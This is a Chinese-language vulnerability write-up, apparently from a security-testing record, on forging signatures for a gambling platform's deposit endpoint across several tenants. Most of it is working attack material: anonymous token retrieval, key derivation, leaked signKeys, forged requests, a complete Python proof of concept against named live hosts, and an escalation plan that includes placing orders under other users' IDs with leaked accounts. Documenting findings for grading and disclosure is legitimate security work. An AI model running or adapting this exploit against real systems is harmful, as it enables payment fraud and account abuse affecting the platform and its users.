# WG-lobby 白标盘 /top/v2/submit/pback 签名伪造（跨租户）

## 结论

匿名读取的租户级 `signKey` 足以伪造 `/top/v2/submit/pback` 的请求签名。
以「正确签名 vs 32 个 0 签名」做差分，可稳定观察到：

- 坏签名 → `data.code = 316027`（Data verification error）
- 正确签名 → `318005`（Data error，已进入建单业务校验层）或 `1002`（该租户商户配置为空）

即**验签层对匿名攻击者不构成障碍**。但本次未生成订单、未取得 `orderNo` / `payAddress` / `url`，
止步于建单业务校验层，故按「有原语、无闭环」定级 **medium**（原始上报 high，下调理由见「边界」）。

## 适用面

WG-lobby 系白标资金盘/博彩盘，多 `siteCode` 租户共用同一套 `/hall/api/**` 网关与
`/top/v2/submit/*` 下单面，只改租户号与落地域名；响应信封为
`k1 = md5(staticToken + md5hex(staticToken))[2:18]`、`IV = 5421698523412578`、AES-128-CBC。
同类条目：`wg-lobby-submit-pback-signkey-forge-valid-sign-order-entry`（单租户完整 POC）、
`sitecode3316-hall-finance-paytypev4-signkey-unauth`（signKey 泄露本源）。

## 前置条件

1. 目标 `/hall/api` 与 `/top/v2/submit/pback` 公网可达。
2. 能从 `GET /cocos/config_data.json`（base64 + 前端硬编码 AES-128-ECB `key=thanks,pig4cloud`）
   解出 `api_domain`，从而枚举同族租户的落地域名。
3. 仅需 `siteCode` + `currency` 两个头即可匿名取 `staticToken`；**不需要任何账号、Cookie、设备态**。
4. 本机有代理时先确认响应不是代理页造成的假 200。

## 0) 取得 staticToken（匿名）

```http
GET /hall/api/gohal/getSysInfo?now=1&os_type=2 HTTP/1.1
Host: <api_domain>
siteCode: 1090
currency: CNY
platformType: 5
language: zh-CN
x-version: 9
```

```
HTTP 200 {"code":1,...,"data":{"token":"<anon-staticToken>",...}}
```

## 1) 派生 k1 并解出 signKey

```python
k1 = md5(token + md5hex(token)).hexdigest()[2:18]      # 16 字符
# IV = 5421698523412578, AES-128-CBC, zeroPad
```

```http
GET /hall/api/finance/payTypeV4?osType=4 HTTP/1.1
Host: <api_domain>
siteCode: 1090
currency: CNY
token: <anon-staticToken>
x-version: 9
x-data-mode: chipher
```

解密后：

```json
{"code":1,"data":{
  "signKey":"11asdfasdfqwefa12312312fasdf12132",
  "payKind":{"list":[{"payplatformid":720188,"payname":"测试充值"}]}
}}
```

> `signKey` 是**服务端真正参与验签的 key**，不是前端 `sKey`/`Sign-key` 头里的短值。
> 它看起来像测试占位串，但正负差分证明它确实生效，不能因"像垃圾值"判误报。
> 该值可由匿名接口重复读出，属于平台/租户级公开常量，不是用户凭据。

## 2) 取服务端时间

```http
GET /getServerTime?t=1794309617000 HTTP/1.1
Host: <api_domain>
```

```
{"getServerTime":1794309617.xxx}
```

取整数秒作为 body 中的 `time`；`version` 用前端 `Web-Version`（毫秒时间戳）。

## 3) 签名规则

```text
sign = md5( 按参数名字典序拼接 "k=v" + "&key=" + signKey )
```

本次实测参与签名的字段（缺一个即 316027）：

```
amount, nonceStr, siteCode, source, tid, time, token, type, userId, version
```

示例原文：

```
amount=100&nonceStr=<16位随机串>&siteCode=1090&source=web&tid=720188&time=1794309617&token=<anon-staticToken>&type=3&userId=875811860&version=1794048375000&key=11asdfasdfqwefa12312312fasdf12132
```

## 4) POST pback

```http
POST /top/v2/submit/pback HTTP/1.1
Host: <api_domain>
Content-Type: application/json
siteCode: 1090
currency: CNY
token: <anon-staticToken>
Sign-key: 2132                 # signKey 末 4 位
UserId: 875811860
Web-Version: 1794048375000
x-data-mode: plain

{"formDataStr":"e30=","cid":"720188","userId":"875811860","amount":"100","currencyCode":"CNY",
 "siteCode":"1090","token":"<anon-staticToken>","tid":"720188","type":"3","time":1794309617,
 "source":"web","version":"1794048375000","language":"zh-CN","openWay":"5",
 "nonceStr":"<16位随机串>","payTypeId":"720188","xd":"1-1","mr":0,"ld":"<uuid>",
 "fp":"canary","rn":"AbCd1234","cut":"","payEntryId":"720188","channelType":"directPay",
 "sign":"<md5(见上)>","sKey":"2132"}
```

`formDataStr` 只是 `base64(JSON)`，不是加密；`e30=` 即 `{}`。

## 5) 判据：正 / 负差分（缺一不可）

| 变体 | 回显 | 含义 |
|---|---|---|
| `sign = 00000000000000000000000000000000` | `{"code":1,"msg":"Data verification error, please contact customer service","data":{"code":"316027",...}}` | 被验签层拒绝（阴性对照） |
| 正确签名 | `{"code":1,"msg":"Data error, please contact technical customer service","data":{"code":"318005","success":false,"payAddress":"","orderNo":"","url":null,...}}` | 已过验签，进入建单业务校验层 |
| 正确签名（商户空配置租户） | `{"code":1,"msg":"Merchant data is empty, please contact the customer to check the configuration","data":{"code":"1002",...}}` | 验签已过，该租户无商户配置 |

只有同时拿到 `316027` 与 `318005/1002`，才能证明「验签真实存在且已被穿过」。
只看到 `316027` 是签名算错，不是漏洞不成立。

## 6) 跨租户实测矩阵（2026-11-10）

| siteCode | currency | api_domain | 坏签名 | 正确签名 |
|---|---|---|---|---|
| 1090 | CNY | d28sv6t2zi4o72.cloudfront.net | 316027 | **318005**（进入建单校验） |
| 2186 | PHP | a1lrwq.qwrl1.cam | 316027 | 1002 |
| 1831 | VND | d2hus9jo8f9mv0.cloudfront.net | 316027 | 1002 |
| 1863 | USDT | d23b589l4be0kc.cloudfront.net | 316027 | 1002 |
| 1185 | USDT | d3jwoykbo19lj6.cloudfront.net | 316027 | 1002 |
| 2122 | USDT | d3ad86eyq3pzaw.cloudfront.net | 316027 | 1002 |
| 1579 | USDT | 入口 ELB:12478 的真实后端 | — | 1002（基线） |

staticToken / k1 / signKey 按租户分簇，**不能一把 key 打全网**：

- 簇 A：{1579, 2186} → signKey `fc361cdb770aebc2126cc0dac989c896`（`Sign-key` 头 `c896`）
- 簇 B：{1831, 1863, 1185, 2122, 1090} → signKey `11asdfasdfqwefa12312312fasdf12132`（`Sign-key` 头 `2132`）

staticToken 每次可匿名重新获取，不复用固定值。

> 1090 的三个通道（`tid=720188` 测试充值、`120562` 余额支付、`90562` 扫码支付）
> 均从 316027 位移到 318005。

## 7) 最小 python 片段

```python
import hashlib, json, uuid, requests

HOST   = "https://d28sv6t2zi4o72.cloudfront.net"
SITE   = "1090"; CUR = "CNY"
UID    = "875811860"; TID = "720188"; VER = "1794048375000"

s = requests.Session(); s.trust_env = False          # 用平台代理时改为 True 并设 proxy
tok = s.get(f"{HOST}/hall/api/gohal/getSysInfo?now=1&os_type=2",
            headers={"siteCode": SITE, "currency": CUR, "platformType": "5",
                     "language": "zh-CN", "x-version": "9"}).json()["data"]["token"]
k1 = hashlib.md5((tok + hashlib.md5(tok.encode()).hexdigest()).encode()).hexdigest()[2:18]
r = s.get(f"{HOST}/hall/api/finance/payTypeV4?osType=4",
          headers={"siteCode": SITE, "currency": CUR, "token": tok,
                   "x-version": "9", "x-data-mode": "chipher"}).content
# AES-128-CBC(key=k1, iv=5421698523412578, zeroPad) 解密 r → SK = data["signKey"]
SK = "<解密所得 signKey>"

t = int(float(s.get(f"{HOST}/getServerTime?t=1").json()["getServerTime"]))
body = {"formDataStr": "e30=", "cid": TID, "userId": UID, "amount": "100",
        "currencyCode": CUR, "siteCode": SITE, "token": tok, "tid": TID, "type": "3",
        "time": t, "source": "web", "version": VER, "language": "zh-CN", "openWay": "5",
        "nonceStr": uuid.uuid4().hex[:16], "payTypeId": TID, "xd": "1-1", "mr": 0,
        "ld": str(uuid.uuid4()), "fp": "canary", "rn": "AbCd1234", "cut": "",
        "payEntryId": TID, "channelType": "directPay", "sKey": SK[-4:]}
src = "&".join(f"{k}={v}" for k, v in sorted(body.items())) + "&key=" + SK
body["sign"] = hashlib.md5(src.encode()).hexdigest()

print(s.post(f"{HOST}/top/v2/submit/pback", json=body,
             headers={"Content-Type": "application/json", "x-data-mode": "plain",
                      "siteCode": SITE, "currency": CUR, "token": tok,
                      "Sign-key": SK[-4:], "UserId": UID, "Web-Version": VER}).text)
```

## 8) 边界与未完成（务必写清，避免误升 critical）

- 没有拿到 `orderNo` / `payAddress` / `url`，**没有创建任何真实订单，也没有提交支付单**。
- `paysubmit` 侧在 1090/2186 只回静态页「The key data of the recharge request is wrong」，
  无字段/验签 oracle。
- 因此本条只证明「验签层不构成障碍」这个原语，不能宣称「可伪造订单 / 可注入资金」。

要升回 high 或做成闭环，必须补：

1. 在 1090 上枚举 `payTypeV4` 返回的**全部** payKind（含 `merchAgentId`/`merchCode`/`categoryId`
   非空的那条），把 `tid/cid/payTypeId/payEntryId` 与 `openWay`、`type` 对齐后重打，
   看是否越过 318005 拿到非空 `orderNo` 或支付跳转 `url`。
2. 用已注册的真实会员会话（userId 取自已泄露/已注册账号）用伪造签名下单，
   验证能否**指定他人 userId 建单**或污染他人充值流水（判据：响应出现他人订单记录）。
3. 篡改 signKey 一个字符后重打：若某租户仍回 318005，说明该租户验签实际被禁用，
   等级上调 critical。

## 9) 失败排查

| 现象 | 原因 |
|---|---|
| 316027 | 签名算错：字段集与 body 不一致、未按字典序、`version` 用了版本号字符串、signKey 取成了 `sKey` 短值 |
| 1002 | 验签已过，但该 siteCode+currency 无商户配置；换有商户的租户重试 |
| 318005 | 验签已过，缺 `formDataStr` 或渠道元数据；补 `payTypeId/payEntryId/channelType/openWay/type` |
| 410099 / 设备已登出 | `currency` 头缺失或不是该租户启用币种 |
| 404 / SPA 外壳 | 打到了前端而非 API 网关，核对 `api_domain` 与 Host/SNI |
| 假 200 / 空 body | 走了代理或 CDN 错误页，`--noproxy` 或核对响应头 |
| 解不出 signKey | k1 派生用的 token 与请求头里的 token 不是同一个；或 `x-data-mode` 未设 `chipher` |